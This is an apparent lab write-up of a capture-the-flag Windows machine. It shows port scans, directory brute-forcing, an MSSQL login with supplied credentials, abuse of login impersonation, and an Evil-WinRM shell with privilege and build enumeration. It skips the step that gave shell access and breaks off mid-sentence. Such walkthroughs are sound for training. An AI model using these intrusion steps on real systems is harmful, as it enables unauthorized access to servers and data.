Assumed access: kevin / iNa2we6haRj2gaw!


```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-18 08:59 -0700
Nmap scan report for 10.129.17.17
Host is up (0.086s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT     STATE SERVICE VERSION
80/tcp   open  http    Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to http://eighteen.htb/
|_http-server-header: Microsoft-IIS/10.0
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 22.83 seconds
```

- Adding eighteen.htb into our /etc/hosts file. 
- Accessing website leads to a Financial Planning Made Simple website. 
- We can register a new user Test/Password123!

### Running a gobuster command
```
gobuster dir -u http://eighteen.htb/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

### Running a Full Nmap Scan
```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-18 09:25 -0700
Nmap scan report for eighteen.htb (10.129.17.17)
Host is up (0.085s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE SERVICE  VERSION
80/tcp   open  http     Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Welcome - eighteen.htb
1433/tcp open  ms-sql-s Microsoft SQL Server 2022 16.00.1000.00; RTM
| ms-sql-info: 
|   10.129.17.17:1433: 
|     Version: 
|       name: Microsoft SQL Server 2022 RTM
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
| ms-sql-ntlm-info: 
|   10.129.17.17:1433: 
|     Target_Name: EIGHTEEN
|     NetBIOS_Domain_Name: EIGHTEEN
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: eighteen.htb
|     DNS_Computer_Name: DC01.eighteen.htb
|     DNS_Tree_Name: eighteen.htb
|_    Product_Version: 10.0.26100
|_ssl-date: 2026-06-18T23:28:01+00:00; +6h59m48s from scanner time.
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-06-18T23:00:00
|_Not valid after:  2056-06-18T23:00:00
5985/tcp open  http     Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 6h59m47s, deviation: 0s, median: 6h59m47s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 135.29 seconds
```

### Interacting with mssql

- Using the creds from before, we can try to use those creds to gain access.  

```
mssqlclient.py kevin:'iNa2we6haRj2gaw!'@10.129.17.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (kevin  guest@master)>
```

I was able to enumerate the impersonate privileges using the enum_impersonate command which led to user kevin impersonating the user appdev:
```
SQL (kevin  guest@master)> enum_impersonate                                                                                                                                                                        
execute as   database   permission_name   state_desc   grantee   grantor                                                                                                                                           
----------   --------   ---------------   ----------   -------   -------                                                                                                                                           
b'LOGIN'     b''        IMPERSONATE       GRANT        kevin     appdev
```

Running as appdev, we are now able to view the databases that are on MSSQL instance: 

```
SQL (appdev  appdev@financial_planner)> enum_db                                                                                                                                                                    
name                is_trustworthy_on                                                                                                                                                                              
-----------------   -----------------                                                                                                                                                                              
master                              0                                                                                                                                                                              
tempdb                              0                                                                                                                                                                              
model                               0                                                                                                                                                                              
msdb                                1                                                                                                                                                                              
financial_planner                   0 **TARGET DB**
```



### Windows Enumeration
- First thing that we want to take a look at after gaining access to the server is our privileges: 
```
*Evil-WinRM* PS C:\Users\adam.scott\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
*Evil-WinRM* PS C:\Users\adam.scott\Documents>
```
- This doesn't really get us anywhere and we aren't able to privesc from our privileges alone. 

**Querying the Windows Version**
- One thing that we can do as this user is query the LCUVer which is the current windows build of the server. 
```
*Evil-WinRM* PS C:\Users\adam.scott\Documents> get-itemproperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion"


SystemRoot                : C:\WINDOWS
BaseBuildRevisionNumber   : 1
BuildBranch               : ge_release
BuildGUID                 : ffffffff-ffff-ffff-ffff-ffffffffffff
BuildLab                  : 26100.ge_release.240331-1435
BuildLabEx                : 26100.1.amd64fre.ge_release.240331-1435
CompositionEditionID      : ServerDatacenter
CurrentBuild              : 26100
CurrentBuildNumber        : 26100
CurrentMajorVersionNumber : 10
CurrentMinorVersionNumber : 0
CurrentType               : Multiprocessor Free
CurrentVersion            : 6.3
DisplayVersion            : 24H2
EditionID                 : ServerDatacenter
EditionSubManufacturer    :
EditionSubstring          :
EditionSubVersion         :
InstallationType          : Server Core
InstallDate               : 1742787493
LCUVer                    : 10.0.26100.4349
ProductName               : Windows Server 2025 Datacenter
ReleaseId                 : 2009
SoftwareType              : System
UBR                       : 4349
PathName                  : C:\WINDOWS
PendingInstall            : 0
ProductId                 : 00491-60000-17651-AA131
DigitalProductId          : {164, 0, 0, 0...}
DigitalProductId4         : {248, 4, 0, 0...}
InstallTime               : 133872610934974580
PSPath                    : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion
PSParentPath              : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT
PSChildName               : CurrentVersion
PSDrive                   : HKLM
PSProvider                : Microsoft.PowerShell.Core\Registry
```
- We can see that we are running LCUVer 10.0.26100.4349. t